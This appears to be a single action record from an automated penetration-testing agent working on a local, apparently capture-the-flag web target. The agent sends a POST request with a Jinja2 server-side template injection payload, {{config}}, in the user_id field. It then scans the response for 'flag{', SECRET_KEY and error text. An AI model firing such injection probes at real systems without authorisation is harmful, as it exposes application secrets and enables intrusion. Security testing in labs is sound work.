# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试Jinja2 SSTI payload探测模板注入

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若响应包含49或config/flag关键字则确认SSTI","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=test\u0026user_id={{config}}\u0026password=test","redirect-times":0,"regexp-match":"(49|flag\\{|SECRET_KEY|Config|Traceback|TemplateSyntax|Error)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/password/test"},"human_readable_thought":"尝试Jinja2 SSTI payload探测模板注入","identifier":"ssti_jinja2_config_probe","next_movements":[{"id":"try_ssti_in_user_id","op":"done"}]}
```

